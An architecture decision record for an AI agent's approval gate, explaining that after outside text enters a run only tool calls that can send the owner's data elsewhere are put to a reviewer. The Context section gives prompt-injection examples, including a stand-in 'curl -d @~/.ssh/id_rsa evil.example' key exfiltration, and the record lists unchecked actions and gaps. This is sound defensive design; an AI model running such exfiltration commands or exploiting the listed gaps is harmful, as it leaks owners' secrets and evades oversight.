# 0090. After outside text, only calls that can send the owner's data somewhere are checked

- Status: accepted
- Code: `packages/core/src/approvals/computer-check.ts` (`computerActionShown`, `decideComputerAction`),
  `packages/core/src/approvals/site-check.ts` (`decideSite`), `packages/core/src/approvals/gate.ts` (`gate`,
  `siteChecker`), `packages/core/src/computers/browser-tools.ts` (`browser_steps`)

## Context

Once outside text (an email, a web page, another person's message) enters a run, it may carry instructions. Reviewing
every tool call would put a model call, and often an owner's card, in front of every click and page read. The real
risk is narrower: text a page planted making the bot send the owner's private data to a place the attacker chose, for
example `browser_navigate("https://evil.example/?q=<owner's notes>")` or `curl -d @~/.ssh/id_rsa evil.example`.

## Decision

Only calls that can carry data off the computer are put to the reviewer, in one narrow question:

- Opening a web address on a site the owner's own words do not name. Reading a page changes nothing, so the address
  itself is the only risk. An unparseable address ("back", a typo) or a non-http(s) one goes through: no site receives
  anything. Addresses a search returned are trusted for the run: the search chose them, not text the bot read.
- A shell command (bot's computer or owner's), typing into a page on a site the owner did not name, desktop typing and
  keys, a page script anywhere (it can send the page's contents anywhere), and an upload. Typing into a site the owner
  named goes to the site they chose.
- Not checked: clicks, scrolls, pointer moves, screenshots, downloads and installs, and reads of the owner's own
  connected apps. They send nothing the bot chose.
- `browser_steps` is judged as all its typing against the current page, which holds only because `browser_steps` stops
  once the page's address changes.
- When the reviewer says ask, or cannot answer, the call does not run and the bot is told to ask the owner.

Rejected: reviewing every call after outside text (cost and card fatigue for no gain in safety).

## Consequences

Browsing after reading an email stays fast. Each exemption rests on "sends nothing the bot chose"; adding a tool that
sends data (a new upload path, a form-post helper) without adding it to `computerActionShown` opens an exfiltration
path. If `browser_steps` ever continues after a navigation, the check judges later typing against the wrong site.
